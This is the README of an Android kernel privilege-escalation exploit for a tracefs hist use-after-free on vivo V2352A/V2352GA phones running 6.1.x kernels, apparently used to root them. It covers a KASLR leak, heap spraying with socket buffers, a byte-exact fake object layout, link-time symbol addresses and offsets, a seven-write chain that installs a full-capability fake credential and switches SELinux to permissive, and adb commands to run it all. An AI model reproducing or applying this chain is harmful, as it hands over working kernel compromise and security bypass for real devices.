# histogram-native — CVE-2026-99235 for vivo V2352A / V2352GA (6.1.x)

Native backend for CVE-2026-99235 (`tracefs` hist field-var UAF -> arbitrary
8-byte kernel write) for the Z9 Turbo family (vivo V2352A / V2352GA, PD2352) on
kernels 6.1.57, 6.1.124 and 6.1.145. It uses the same layout and usage model as
`wacom-native` and `timer-native`, and is integrated into the
`TimerZ9Turbo-src` app.

The chain starts from `u:r:shell:s0` with uid 2000 under SELinux Enforcing. It
does not unlock the bootloader and provides temporary root only: a hard reboot
restores the original state.

| Binary | Kernel | Device |
|---|---|---|
| `histogram` | `6.1.145-android14-11-maybe-dirty` | V2352GA / PD2352 |
| `histogram-6.1.124` | `6.1.124-android14-11-maybe-dirty` | V2352A |
| `histogram-6.1.57` | `6.1.57-android14-11-maybe-dirty` | V2352A |

```powershell
.\build.cmd                    # NDK 29 aarch64 static build + publish into ..\TimerZ9Turbo-src\app\src\main\assets\
python .\verify_histogram.py   # host-side checks, no device required
python .\gen_targets.py        # regenerate target-*.h from the Images + BTF
```

`build.cmd` copies each `target-<release>.h` to `target.h`, compiles
`main.c util.c trace.c cve.c cred.c vr.c selinux.c ksu.c` with
`-O2 -std=gnu11 -static -fno-stack-protector -fno-pic -Wall -Wextra -Werror`
and publishes the resulting binaries into the app assets as `histogram`,
`histogram-6.1.124` and `histogram-6.1.57`. Binaries and the temporary
`target.h` are ignored by git.

## Status

- Host build and `verify_histogram.py`: `BUILD_OK`, `HISTOGRAM_VERIFY=PASS`.
- App `TimerZ9Turbo-src`: `:app:testDebugUnitTest` passes (164 tests, 0
  failures) and `:app:assembleRelease` produces
  `RootMyZ9Turbo-v2.0(50)-arm64-v8a-release.apk` (2,729,509 bytes) with
  matching 297,200-byte `histogram`, `histogram-6.1.124` and `histogram-6.1.57`
  assets.
- **Optimization build (unverified on device)**: the chain now uses the
  reference 5.15.197 fast paths — 7-write fake-cred install (two pointer
  stores instead of six field stores), shared power `event_file` cache,
  newest-first named-trigger walk, persistent `pfast` capture poller,
  persistent `kfast` kprobe reader with per-call fallback to the slow 99163
  reader, and reduced per-read tracefs work. The device results below are from
  the earlier 11-write build; runtime validation of this build is still
  pending.

### On-device results (V2352GA, 6.1.145, 2026-12-20, 11-write build)

1. **Run 1 (unpinned write child)**: 7 writes passed (`arm`, `vr.tp`,
   `vr.flags`, `vr.tagB`, `cred.uid`, `cred.suid`, `cred.euid`). Write #8
   (`cred.fsuid`) missed the reclaim for 6 rounds / 3072 sends. Cause: the
   write child was not pinned, so the scheduler moved it after `del_h1` and
   the freed slot stayed on the old CPU's freelist.
2. **Run 2 (CPU 6 pinned + 64-send top-up)**: 4 writes passed (`arm`,
   `vr.tp`, `vr.flags`, `vr.tagB`). Write #5 (`cred.uid`) still missed the
   reclaim for 6 rounds / 3456 sends even with pinning. Cause: pinning one CPU
   is not sufficient. A foreign 2k allocation can take the slot between
   `kfree(hist_trigger_data)` and the first send, or the slot can sit on a
   partial list the pinned CPU does not reach before verification; opening
   socketpairs or reading the trigger file after `del_h1` also left the slot
   exposed.
3. The 5.15.197 engine's **hold-and-capture** design was ported (section 4):
   one helper per CPU cycles datagram queues from before `del_h1`, the parent
   polls `pay+0xE0` with the 99163 reader, freezes the helpers, tops up every
   CPU from pre-opened pairs and runs the 12-field slot verification.
4. **Run 3 (hold-and-capture, build 2026-12-20 12:10:48)**: full chain
   **PASS, 11/11 writes** (`arm`, `vr.tp`, `vr.flags`, `vr.tagB`,
   `cred.uid`, `cred.suid`, `cred.euid`, `cred.fsuid`, `cred.securebits`,
   `cred.cap_bset`, `selinux`). Every write logged
   `capture hit` + `slot verified (capture frozen, topup=512)`; most needed
   `polls=1`, write #3 (`vr.flags`) needed `polls=5`.
   - Worker reported `uid=0 euid=0`.
   - Shell status: `CapInh=0`, `CapPrm=000001ffffffffff`,
     `CapEff=000001ffffffffff`, `CapBnd=000001ffffffffff`, `CapAmb=0`,
     `Seccomp: 0`.
   - `ksud late-load rc=0`, `[ksu] module live`,
     `debug_version=Kernel Version: 35136`, `modules_final=1`, SELinux
     restored to `Enforcing`.
   - App confirmed `[ksu] kernel confirmed: version=35136`,
     `[+] KernelSU confirmed` and `[+] root shell available`, then stopped
     `adbd` to close the ADB TCP port (expected).

> After a successful root, hard reboot the device to clean up the parked
> write children and frozen helpers, `ok_to_free_tracepoints=0` and the
> `kernelsu` module. The root is temporary and does not survive a reboot.

## 1. How CVE-2026-99235 works (5.15.197 engine)

1. **H1** on `power/suspend_resume`:
   `hist:name=h1x:keys=common_pid` (a histogram with no variables, used as
   the compatible histogram).
2. **H2** on `kmem/rss_stat`:
   `hist:name=<tag>:keys=common_pid:onmatch(power.suspend_resume).cc_99235(val)`.
   While parsing H2, `create_field_var_hist()` finds H1 (matching keys only),
   stores `H1->hist_trigger_data` in `H2->field_var_hists[]` **without taking
   a reference**, and creates the field-var histogram **H3** on `power`.
3. Deleting H1 frees its `hist_trigger_data` (2024 B, `kmalloc-2048`). H2
   keeps the dangling pointer.
4. The slot is reclaimed with a 1600-byte `AF_UNIX SOCK_DGRAM` skb containing
   fake `hist_trigger_data -> trace_event_file -> trace_event_call ->
   trace_event_class (reg = trace_event_reg) -> tracepoint (static_call_key =
   T, iterator = V, funcs = ...)`.
5. Deleting H2 runs `unregister_field_var_hists()` ->
   `event_hist_trigger_parse("!hist", fake_file, cmd)` ->
   `hist_unregister_trigger()` -> `trace_event_trigger_enable_disable(file, 0)`
   -> `class->reg(call, TRACE_REG_UNREGISTER, file)` -> `trace_event_reg()` ->
   `tracepoint_probe_unregister()` -> `tracepoint_remove_func()` ->
   `tracepoint_update_call()` -> `__static_call_update()` ->
   **`*(u64 *)T = V`** (one arbitrary 8-byte write).
6. **Mandatory first write of every boot**: `ok_to_free_tracepoints = 0` (low
   byte). The write lands before `release_probes()`, so the fake probe array is
   parked on `early_probes` instead of being `kfree()`d. Without this, the skb
   would still hold a freed pointer -> UAF / double free -> panic. Note that
   `early_probes` starts at `T+4`; the arm readback shows the high bytes
   overwritten by the parked payload pointer (e.g. `0x...00000000`) while the
   low byte 0 is the real flag, so this write is verified on the low byte only.
7. Every write runs in its own forked child: `do_prep` -> `do_fire` -> read
   back the target to verify -> **park forever** (`sleep(600)`) holding its
   payload sockets. The parent keeps the uid 2000 shell.

## 2. Port to 6.1.x

BTF and struct layouts are identical across 6.1.57, 6.1.124 and 6.1.145; all
values are generated by `gen_targets.py` from the release Image kallsyms,
call-site disassembly and `vmlinux.btf`.

| Item | 5.15.197 | 6.1.57 / 6.1.124 / 6.1.145 port |
|---|---|---|
| `hist_trigger_data` (0x7E8), `trace_event_file/call/class`, `tracepoint`, `event_trigger_data`, `ftrace_event_field`, `field_var_hist` (16 B) | same | **identical** (BTF) |
| `cred` size 0xB0: uid 0x04, gid 0x08, suid 0x0c, sgid 0x10, euid 0x14, egid 0x18, fsuid 0x1c, fsgid 0x20, securebits 0x24, cap_inheritable 0x28, cap_permitted 0x30, cap_effective 0x38, cap_bset 0x40, cap_ambient 0x48, security 0x78, user 0x80, user_ns 0x88, ucounts 0x90, group 0x98 | same | **identical** (BTF) |
| `task_struct` | tasks 0x4D0, pid 0x5D8, real_cred 0x790, cred 0x798 | **tasks 0x550, pid 0x630, real_cred 0x830, cred 0x838** |
| `thread_info` | - | 48 B; flags 0x00, cpu 0x28, tag A byte 6 of flags, tag B at 0x2c, `__state` at 0x30 untouched |
| kCFI | needs `trace_event_reg.cfi_jt` | **no `.cfi_jt`** on any of the three builds -> `class->reg = trace_event_reg` directly |
| KASLR leak | stacktrace anchors | **kmem ring**: same-value `setuid(getuid())`/`setgid`/`setreuid`/`setregid` -> `prepare_creds()` -> `kmem_cache_alloc` record in `trace_pipe_raw`; return address = call + 4. Slide = site - link site, must be 2 MiB aligned and below 0x4000000000; leaked cred pointer must be a kernel pointer |
| Synthetic read | `sN=<raw> sN+1=...` | 6.1.145 prints `sN=(efault)<raw>sN+1=...` with no separator; `parse_synth_fields()` handles both formats and only accepts records emitted by the current PID |
| `hbv` synthetic stuck busy | delete / recreate | `synth_ensure()` accepts an existing `hbv char[] s0..s8` definition; `clean_hbv_hist()` removes leftovers from killed runs |
| Payload | guard node + fullhtd + trigger copy | **same as the verified 6.1.145 Rust stage0/stage1 demo**: fake file `triggers` points directly at H3, `funcs[]` at `pay+0x10`, `class->probe = pay+0x5F0` |
| Post-fire readback | read target | target readback via `kfast` when active, else the 99163 reader; **never read the `rss_stat` trigger file after fire** (it can wedge the next prep) |
| Post-exploitation | fake cred B/C + LKM relink + helper KOs | **99491-style worker** (same as `wacom-native`): fork child `execve("/proc/self/exe", "wait")` for a private cred -> `vr.ko` disarm -> 2-write fake cred swap -> SELinux window -> `ksud late-load` |
| kprobe/notifier gate | required | **omitted** on 6.1.x (no gate, no LKM relink, no helper KOs) |

### 2.1 Per-profile target values

`target-6.1.<release>.h` stores 9 link-time kernel symbols, `prepare_creds`
and `dup_task_struct` allocation return addresses (call + 4), task allocation
size bounds (`0x1500..0x1780`), 55 BTF offsets and the `.data .. __bss_stop`
bounds used to validate static write targets.

| Profile | Device | `prepare_creds` site (low 21 bits) | `dup_task_struct` site (low 21 bits) | `.data .. __bss_stop` |
|---|---|---|---|---|
| 6.1.145 | V2352GA / PD2352 | `0xe9a30` | `0xae0b0` | `0xffffffc00a1c0000 .. 0xffffffc00a5aaec0` |
| 6.1.124 | V2352A | `0xe8ec0` | `0xad6e8` | `0xffffffc00a180000 .. 0xffffffc00a5e7940` |
| 6.1.57 | V2352A | `0xeaa48` | `0xafa48` | `0xffffffc00a0c0000 .. 0xffffffc00a504dd0` |

Link-time symbols for 6.1.145 (slid at runtime by `g_slide`):

| Symbol | Link-time address |
|---|---|
| `trace_event_reg` | `0xffffffc00820f108` |
| `global_trace` | `0xffffffc00a2787c0` |
| `named_triggers` | `0xffffffc00a27aa68` |
| `trigger_hist_cmd` | `0xffffffc00a27af80` |
| `init_task` | `0xffffffc00a1dfc00` |
| `ok_to_free_tracepoints` | `0xffffffc00a44a77c` |
| `selinux_state` | `0xffffffc00a5586a8` |
| `__tracepoint_sys_exit` | `0xffffffc00a3cb2c0` |
| `sysctl_bootid` | `0xffffffc00a579cc8` |

`init_task` and `sysctl_bootid` are generated for profile parity and
verification; the 6.1 chain itself uses the other seven symbols.

### 2.2 Payload layout (1600 bytes -> `kmalloc-2048`)

| Offset | Fake object | Key fields |
|---|---|---|
| 0x000 | `hist_trigger_data` (the freed H1 slot) | `event_file` (+0xE0) = `pay+0x100` |
| 0x010 | `tracepoint_func funcs[]` | `funcs[0].func = pay+0x5F0`, `funcs[0].data/file = pay+0x100`, `flags = 0`; `funcs[1].func = NULL` for 1 -> 0 removal |
| 0x100 | `trace_event_file` | `event_call` (+0x10) = `pay+0x200`, `tr` (+0x28) = `global_trace`, `triggers` list (+0x38) = H3 node, `flags` (+0x48) = 0x41, `sm_ref` (+0x50) = 1, `tm_ref` (+0x54) = 1 |
| 0x200 | `trace_event_call` | `class` (+0x10) = `pay+0x300`, `tp` (+0x18) = `pay+0x580`, `flags` (+0x70) = 0x10 (`TRACE_EVENT_FL_TRACEPOINT`) |
| 0x300 | `trace_event_class` | `system` = `pay+0x540` (`"zzz"`), `probe` (+0x08) = `pay+0x5F0`, `reg` (+0x18) = `trace_event_reg`, `fields` list (+0x30) = `pay+0x3A0` |
| 0x3A0 | `ftrace_event_field` `"val"` | name = `pay+0x560` (`"val"`), type = `pay+0x570` (`"int"`), `filter_type = 0`, `offset = 16`, `size = 4`, `is_signed = 1` |
| 0x400 | fake `cred` (first cred write only) | 0xB0 bytes: `usage = 0x1000`, uid..fsgid and securebits 0, all five capability sets `CAPFULL`, old cred's `security`/`user`/`user_ns`/`ucounts`/`group` pointers copied; fits in the gap `0x3D0..0x520` |
| 0x580 | `tracepoint` | name `"qqq"`, `static_call_key` (+0x18) = `T`, `iterator` (+0x28) = `V`, `funcs` (+0x40) = `pay+0x010` |
| 0x5F0 | fake probe function pointer | never called; matched and removed by `tracepoint_probe_unregister()` |

Strings live at `pay+0x520` (`"qqq"`), `pay+0x540` (`"zzz"`), `pay+0x560`
(`"val"`) and `pay+0x570` (`"int"`).

`verify_slot()` verifies the payload slot before H2 is deleted. The slow path
runs 12 `kv_check(field + 8, ...)` checks (`htd->file`, `file->call`,
`file->tr`, `file->triggers`, `call->tp`, `call->flags`, `class->probe`,
`class->reg`, `tp->sckey`, `tp->iter`, `tp->funcs`, `funcs[0]`), each reading
9 bytes through the 99163 reader and comparing the qword plus the following
byte. When `kfast` is active, `verify_slot()` instead reads 14 qwords in one
`kread_many64()` batch (adds `file->triggers + 8` and `call->class`); on any
read failure it falls back to the slow 12-check path.

### 2.3 `run` write chain (7 writes)

| # | Target | Value | Verify | Purpose |
|---|---|---|---|---|
| 1 | `ok_to_free_tracepoints` | `cur & ~0xff` | low byte | park the fake probe array on `early_probes` |
| 2 | `__tracepoint_sys_exit + 0x40` (`funcs`) | `0` | exact | disable `vr.ko`'s global `sys_exit` kill path |
| 3 | `task + 0x00` (`thread_info.flags`) | `0` | tag A | clear work bit + tag A |
| 4 | `task + 0x28` (`thread_info.cpu`, tag B at +0x2c) | `0` | tag B | clear CPU slot + tag B; `__state` at +0x30 untouched |
| 5 | `task + 0x830` (`real_cred`) | `pay + 0x400` | exact | point `real_cred` at the fake cred embedded in this write's payload |
| 6 | `task + 0x838` (`cred`) | `pay + 0x400` | exact | point `cred` at the same fake cred |
| 7 | `selinux_state` | `cur & ~0xff` | low byte | `enforcing=0`, preserving `checkreqprot`, `initialized` and `policycap[]` |

The old cred's five reference pointers (`security`, `user`, `user_ns`,
`ucounts`, `group` at `cred+0x78..0x9f`) are read once before the first write;
the old cred is leaked (never `put_cred`ed) so those objects stay valid. The
fake cred lives at `pay+0x400` in the first cred write child's payload, which
parks forever. `write` mode still performs only write #1 for bootstrap tests.

`verify_target()` supports four checks: `VERIFY_EXACT` (qword equals `V`),
`VERIFY_LOW_BYTE` (low byte equals `V & 0xff`), `VERIFY_TAG_A` (byte 6 of the
`task+0x00` qword is 0) and `VERIFY_TAG_B` (byte at `task+0x2c` is 0).

`is_writable()` validates static targets (arm, `vr.tp`, `selinux_state`)
against the profile's link-time `.data .. __bss_stop` bounds after removing
the slide. Slab targets (`task`, `cred`) come from the kmem leak and are not
range-checked.

### 2.4 Capabilities after the chain

The fake cred sets all five capability sets (`cap_inheritable`, `cap_permitted`,
`cap_effective`, `cap_bset`, `cap_ambient`) to `CAPFULL = 0x1ffffffffff`, with
uid..fsgid and securebits all zero. The worker wakes with `uid=0 euid=0`,
forks and `execve()`s `/system/bin/sh` to run `ksu_stage.sh`; the new shell cred
keeps all five sets at `000001ffffffffff`:

| Field | Value | Source |
|---|---|---|
| `CapInh` | `000001ffffffffff` | fake cred `cap_inheritable` |
| `CapPrm` | `000001ffffffffff` | recomputed by `execve` from full `cap_bset` |
| `CapEff` | `000001ffffffffff` | recomputed by `execve` |
| `CapBnd` | `000001ffffffffff` | fake cred `cap_bset` |
| `CapAmb` | `000001ffffffffff` | fake cred `cap_ambient` |

All five sets are equal, so `cap_ambient_invariant_ok()` holds and `execve`
does not return `-EPERM`. `ksu_stage.sh` still checks `CapBnd ==
000001ffffffffff` before running `ksud late-load`.

### 2.5 Fast paths (reference 5.15.197 parity)

- **Shared cache.** `cve_shared_init()` maps one `MAP_SHARED` page before any
  fork. `find_fpower()` caches the static power `event_file` address there
  (`fp`) so later write children skip the 5-read walk; the same page also
  carries `last_pay` (the first cred write's H1 slot) and the `kfast` state.
- **Newest-first walk.** `named_h1()` starts at `named_triggers.prev` and
  follows `named_list.prev`, finding the freshly created `h1x` on the first
  entry instead of walking all older named triggers.
- **Slow reader cleanup.** `cve_prepare()` builds the `hbv` synthetic event
  once in the parent (`kread_prepare()`); forked children inherit the ready
  flag. Each `kread_batch()` consumes persistent per-CPU `trace_pipe_raw` fds
  (no per-read open/close of 8 files), uses a static 256 KiB trace buffer and
  the fixed trigger sequence; `kread64()`/`kread_bytes()`/`kread_str()` share
  it.
- **`pfast` capture poller.** `pfast_setup(pay+0xE0)` creates one anonymous
  `hbv` hist trigger before H1 is deleted and opens `/trace_pipe` as a
  consuming non-blocking reader (draining old prep records first). Each poll
  toggles rss_stat/tracing, fires one page fault and parses the newest `hbv`
  record; no 2024-byte hist object is allocated during capture. After 8
  unproductive polls it removes the trigger and falls back to the slow
  `kread64()` poll within the same 3 s budget. `pfast_cleanup()` removes it
  after the top-up and before `verify_slot()`.
- **`kfast` kprobe reader.** `kfast_try_enable()` attempts to create
  `p:kprobes/ekread __arm64_sys_gettid v=+0(+8(%x0)):x64` (filtered to the
  parent tid, extended per write child to include the child tid). If tracefs
  rejects the kprobe, the chain logs `fast reader: kprobe unavailable` and
  stays on the slow reader. When active, each read is one `gettid` syscall per
  8 bytes plus one trace read; `verify_slot()` uses one 14-qword batch.
  `kread_cleanup()` disables and removes the kprobe.
- **Fake cred.** Two pointer writes replace six credential field writes
  (section 2.3), removing four UAF cycles, 32 capture helpers and their
  parked memory.

### 2.6 Credential/task discovery and post-exploitation

The kmem ring record layout is `[pid-4] [site] [ptr] [req] [alloc]`, the same
scanner used by `wacom-native`:

- `fork()` yields the `task_struct` (`dup_task_struct`, call-site low 21 bits
  `TASK_SITE_LOW21`, request/alloc size in `0x1500..0x1780`) recorded under the
  parent PID.
- The child blocks on fd 3 and then `execve("/proc/self/exe", "wait")`; the
  `execve` allocates its private committed cred (`prepare_creds`, request
  `0xb8`, alloc `0xc0`, call-site low 21 bits `CRED_SITE_LOW21`) recorded under
  the child PID. The child then writes `CHILD_HELLO` (`0x52445931`) on fd 4.
- `discover_cred()` starts tracing before the fork, reads `trace_pipe_raw` from
  all 8 CPUs, scans both records, and retries up to 4 times. The wait child is
  pinned to `g_cpu` (default 0, `--cpu N`).
- Once the parent opens the SELinux permissive window, it wakes the worker by
  writing `'A'` (or `'S'` for safemode) to fd 3. The worker sends heartbeat
  `'H'`, reports `{magic=0x50474552, uid, euid}` on fd 4, optionally disables
  modules for safemode, opens `/sys/fs/selinux/enforce` and writes `"0"`, then
  runs `ksu_late_load()`.

`ksu_stage.sh` (same behaviour as `wacom-native`) is written to
`/data/local/tmp/ksu_stage.sh` (mode 0755) before any write:

1. Print `uid`, SELinux mode and `grep -E '^(Cap|Seccomp)' /proc/self/status`.
2. Read `/data/local/tmp/su_manager_pkg` and `/data/local/tmp/ksud_path`;
   abort if either is missing (the missing-package branch restores
   `enforce=1`).
3. Verify `CapBnd == 000001ffffffffff`; abort and restore `enforce=1` otherwise.
4. Run `ksud late-load --allow-shell --package-name <pkg>`.
5. Wait up to 100 x 0.2 s for `^kernelsu ` in `/proc/modules`.
6. Poll `ksud debug version` up to 10 x 0.2 s for `Kernel Version:`.
7. Print `modules_final`, run `echo 1 > /sys/fs/selinux/enforce` and print the
   resulting `enforce` value.

The parent reads `/sys/fs/selinux/enforce` after the worker exits and logs
`Enforcing` (or tries to restore it if still permissive). `ksu_cleanup()`
removes `ksu_stage.sh`. The app's final confirmation uses `ksud debug version`
(kernel API), not log text.

## 3. Modes and usage

```text
histogram [probe|leak|write|run|build] [safemode] [--quiet] [--cpu N]

probe   read-only environment check (uid/selinux/tracefs/manager files)
leak    KASLR slide leak only via the kmem ring (no UAF, no kernel write)
write   UAF bootstrap: one verified write ok_to_free_tracepoints=0
run     full chain (7 writes + ksud late-load); add "safemode" to write
        /data/adb/modules/*/disable before loading ksud
build   print "histogram build ..." and "histogram profile ..." (app staging probe)
wait    internal: exec'd child stage (hello on fd 4, block on fd 3, report, ksud)
```

- `probe` checks the kernel release/machine, `uid/euid`, SELinux context
  (must contain `shell`), tracefs access (`kmem` directory, writable `rss`,
  `power`, `syn`, `tracing_on`, readable `trace`, 8 readable
  `trace_pipe_raw` files), ring buffer size, `panic_on_oops` and the presence
  of the two manager files.
- `leak` grows the ring, enables kmem events, leaks the slide via the
  `prepare_creds` call site, disables kmem events and restores the ring. It
  performs no UAF write and is safe to repeat.
- `write` enables tracefs, calibrates the slide, disables kmem events, checks
  for leftover `cc_99235` triggers, prepares `cc_99235` (and `hbv`), tries to
  enable `kfast`, and runs `hist_arm_oktf()`. It consumes the clean boot state:
  hard reboot before any further chain run.
- `run` checks the manager files and writes `ksu_stage.sh`, enables tracefs,
  calibrates, checks leftovers, discovers cred/task, disables kmem events,
  prepares `cc_99235`/`hbv`, tries to enable `kfast`, reads
  `ok_to_free_tracepoints` and refuses if its low byte is already 0 (hard
  reboot required), reads the worker cred's reference pointers, then runs arm
  -> `vr_disarm()` -> `install_fake_cred()` (2 writes) ->
  `selinux_window_store()` -> wake -> report -> waitpid -> Enforcing check ->
  cleanup.
- `build` prints the two plain lines the app staging probe matches:
  `histogram build histogram-native-1.0` and `histogram profile 6.1.145`
  (profile varies by binary).
- `--cpu N` selects the CPU used to pin the wait/discovery child (default 0);
  the per-write UAF prep still prefers CPU 6. `--quiet` suppresses
  timestamped log output (`wlog`); `probe` and `build` output is printed
  directly.

Manual run (when `adb devices` lists the phone; `/data/local/tmp/su_manager_pkg`
and `/data/local/tmp/ksud_path` plus the selected ksud must be staged as the
app does):

```powershell
adb push .\histogram /data/local/tmp/histogram
adb shell chmod 755 /data/local/tmp/histogram

# 1) pre-check tracefs + slide (no UAF, repeatable)
adb shell 'cd /data/local/tmp && ./histogram leak'

# 2) environment probe
adb shell 'cd /data/local/tmp && ./histogram probe'

# 3) one bootstrap write (ok_to_free_tracepoints=0); hard reboot afterwards
adb shell 'cd /data/local/tmp && ./histogram write'

# 4) full chain (on a clean boot; app stages manager files / ksud)
adb shell 'cd /data/local/tmp && ./histogram run'
adb shell 'cd /data/local/tmp && ./histogram run safemode'
```

### App integration (`TimerZ9Turbo-src`)

- **Advanced -> Experiment: CVE-2026-99235** (default off): when enabled, the
  app selects the `histogram` backend and overrides the Wacom backend.
- The app stages the matching asset (`histogram`, `histogram-6.1.57` or
  `histogram-6.1.124`) to `/data/local/tmp/histogram`, passes `backend`
  through the AIDL service, and launches the binary with `run` or
  `run safemode`.
- The ADB runner uses the same asset/args helpers and performs the pre-check
  with `./histogram leak` in up to 5 fresh processes (3 s timeout each) before
  the real run.
- Completion is reported through the `HISTOGRAM_COMPLETION_PATH` environment
  variable (with `WACOM99491_COMPLETION_PATH` and `TIMERZ9_COMPLETION_PATH`
  fallbacks). The app pre-creates the completion file and removes it on
  timeout; the native side only opens/truncates it with `O_WRONLY | O_TRUNC`
  and writes a single byte, never creating the file.

## 4. Hold-and-capture reclaim and safety

### Hold-and-capture reclaim (ported from the 5.15.197 engine)

`do_prep()` still pins the write child to one online CPU (prefers CPU 6, then
the highest online CPU) **before H1 is created**, and never restores the
affinity. However, pinning a single CPU was not sufficient on this device:
after `kfree(hist_trigger_data)`, a foreign 2k allocation can take the 2024 B
slot before the first send, and the slot can sit on a partial list the pinned
CPU does not reach before verification. The port therefore uses
hold-and-capture:

- Before deleting H1, the parent pre-opens `CAPTURE_PARENT_PAIRS` (4)
  `AF_UNIX SOCK_DGRAM` socketpairs with 16 MB `SO_SNDBUF`/`SO_RCVBUF` for the
  top-up.
- One `nice(19)` helper is spawned per allowed CPU (up to 8). A helper pins its
  CPU, opens its own socketpair, duplicates its two control fds with `F_DUPFD`
  (starting at 30 and 31), closes every inherited fd in 3..255 except those
  (including the write child's status pipe), signals ready with `'R'` and
  waits for `'G'`.
- `capture_go()` releases the helpers; after a 10 ms settling delay each helper
  cycles its datagram queue between `qlo` and `qhi`. Defaults: `qhi=384`,
  `qlo=222` (58%); `qhi` is capped to
  `/proc/sys/net/unix/max_dgram_qlen - 32` and a minimum of 64.
  - Below `qhi`: up to 8 `recv()` and up to 16 `send()` (non-blocking).
  - Above `qlo`: up to 2 `recv()` and 1 `send()` -- net -1 per iteration, but
    it allocates again every iteration so a slot freed by the `recv()` is
    reclaimed immediately on the same CPU; `usleep(100)` on `EAGAIN`.
  - At `qlo`: `usleep(500)`.
  - The newest skbs (which may hold the freshly freed slot) stay below `qlo`
    and are not drained.
- H1 is deleted immediately afterwards. **No socketpair is opened and no
  trigger file is read between `del_h1` and slot verification**; only payload
  sends through pre-opened sockets (and removing the `pfast` poller after the
  top-up) happen in that window.
- The parent polls `pay + HTD_FILE` (`pay+0xE0`) until it equals
  `pay + FILE_OFF` (`pay+0x100`) or `CAPTURE_BUDGET_MS` (3000 ms) expires,
  sleeping 1 ms between polls. The poll uses the `pfast` persistent hist
  trigger + `/trace_pipe` reader built just before `del_h1` (no hist allocation
  during capture); if `pfast_setup()` fails or 8 polls produce nothing, it
  removes the trigger and falls back to the slow `kread64()` poll in the same
  budget.
- On hit, `capture_freeze()` sends `SIGUSR1` to all helpers. The handler sets
  `g_spray_frozen`; each helper then parks in
  `while (pause(), g_spray_frozen) { }` (interruptible sleep, state `S`, zero
  CPU, no timers, no periodic wakeups). Helpers are not resumed after a
  successful write.
- The parent sleeps 10 ms, then `topup_all_cpus()` temporarily pins itself to
  every allowed CPU and sends `CAPTURE_PER_CPU_TOPUP` (64) payload skbs per
  CPU (512 total on 8 CPUs) from the pre-opened parent pairs (up to 480 sends
  per pair) to claim any slot still on a CPU freelist, then restores its
  pinned CPU.
- If the poll missed, the parent reads `pay+HTD_FILE` once more (through
  `pfast` if still active), removes the `pfast` trigger, then runs
  `verify_slot()` on a hit; if it fails and the slot read still looks right,
  the verify is retried once after 10 ms.
- On success, the helpers stay frozen/parked forever; they hold the payload
  skbs (including the one occupying the freed slot) until hard reboot. On
  failure, `capture_stop()` sends `SIGTERM` and reaps every helper; the parent
  rolls back (removes H2 and H1) **only** if `del_h1` was a no-op (the
  `power` trigger file still contains `name=h1x`). Otherwise it logs
  `ABORT: slot not reclaimed` / `ABORT: reboot before any further trigger
  work` and the chain stops; H2 is never deleted in that case.

Log lines per write:

```text
[hist] prep h2w1: capture helpers=8 qhi=384 qlo=222 parent_pairs=4
[hist] prep h2w1: capture hit polls=1 topup=512
[+] prep h2w1: slot verified (capture frozen, topup=512)
```

### Edge cases and safety rules

- **One chain run per boot.** After `write` or `run` starts writing, do not run
  another chain on the same boot; hard reboot to clean up
  (`ok_to_free_tracepoints=0`, parked payloads, `kernelsu` module). `run`
  reads `ok_to_free_tracepoints` and refuses if its low byte is already 0.
- **Parked processes and memory.** Each successful write leaves one write child
  in `for (;;) sleep(600)` (wakes once every 10 minutes) and 8 frozen helpers
  in `pause()` (zero CPU). The write child keeps its 4 top-up socketpairs; the
  helpers keep their own queues. Each helper holds roughly 222-384 skbs of
  1600 B (`kmalloc-2048` payload + `sk_buff`), and the parent top-up adds up to
  512 skbs per write: roughly 6-7 MB of parked skbs and ~9 processes per write,
  or ~63 processes and ~45 MB for the full 7-write chain. This is RAM, not
  CPU, and everything is cleared by a hard reboot. Do not kill parked
  helpers/children after success (closing their sockets would free the payload
  skb and crash the kernel on the dangling trigger reference).
- **Tracefs after a fresh boot.** `leak`/`run` can fail inside one process
  even though tracefs becomes ready a few seconds later. The app pre-check
  runs `histogram leak` in up to 5 fresh processes; inside one process
  `trace_enable()` retries by wall clock for at most 500 ms (60 ms + 140 ms
  sleeps per round) and verifies readiness by the effect of kmem records in
  the text trace.
- **No blind write.** `do_prep()` returns success only after `verify_slot()`
  confirms the payload fields in the freed slot (12 checks slow / 14 qwords in
  one `kfast` batch); `do_fire()` runs only after that. If the reclaim fails,
  the child logs `ABORT`, the parent stops the chain, and H2 is not deleted
  (it still holds the dangling pointer) -> hard reboot.
- **Never read `rss_stat` trigger after fire.** `do_fire()` neither reads nor
  scans the trigger file; the result is verified by reading back the target
  (`VERIFY_EXACT`, `VERIFY_LOW_BYTE`, `VERIFY_TAG_A`, `VERIFY_TAG_B`). The
  trigger file can return `EINVAL` for entries it actually accepts, so writes
  are verified by effect rather than return value.
- **99163 read quirks.** The synthetic `hbv` event can stay busy after an
  aborted run (`synth_ensure()` accepts an existing correct definition).
  The `/trace` write is a stub, so records are filtered by matching the
  line's `TASK-PID` field to `getpid()`. The 6.1.145 `print_synth_event`
  `(efault)` prefix and missing separator are handled by parsing the first
  byte between `sN=` and `sN+1=`.
- **`vr.ko`.** It cannot be removed without unlocking the bootloader; the
  chain uses the same three zero writes as `timer-native`/`wacom-native`. The
  tracepoint `funcs` store runs first to disable the global `sys_exit` kill
  path; `task+0x00` clears the work bit + tag A, and `task+0x28` clears the
  CPU slot + tag B inside the 48-byte `thread_info` without touching
  `__state` at +0x30.
- **SELinux.** The chain writes exactly 8 bytes at `selinux_state` (not
  `state - 7`), clearing only `enforcing` while keeping `checkreqprot`,
  `initialized=1` and `policycap[]`. The uid-0 stage script restores
  `Enforcing` after ksud loads; the parent (uid 2000) only reads
  `/sys/fs/selinux/enforce` afterwards. If restoring fails, the device may
  remain permissive -> reboot.
- **Manager.** There is no offline KO binder/relink; the chain always uses
  the selected manager's `ksud late-load` (SukiSU / KernelSU / FinaSU with
  `libksud.so` and `android14-6.1` `kernelsu.ko`).
- **`write` mode** performs only the `ok_to_free_tracepoints` bootstrap write
  and also leaves tracefs occupied until hard reboot. Use `leak` for a safe
  pre-test.
- **Relevant kernel configuration** (from the reference 6.1.x configs):
  `CONFIG_SLUB=y`, `CONFIG_SLUB_CPU_PARTIAL=y`,
  `CONFIG_SLAB_FREELIST_RANDOM=y`, `CONFIG_SLAB_FREELIST_HARDENED=y`,
  `CONFIG_MEMCG_KMEM=y`, `CONFIG_KFENCE=y`, `CONFIG_SLUB_MIRROR=y`; cmdline
  includes `rcu_nocbs=0-7 rcupdate.rcu_expedited=1`. On the vendor 6.1.145
  image, `event_hist_trigger_free -> destroy_hist_data -> kfree` is synchronous
  (confirmed by disassembly), but the post-`kfree` window still requires
  hold-and-capture.
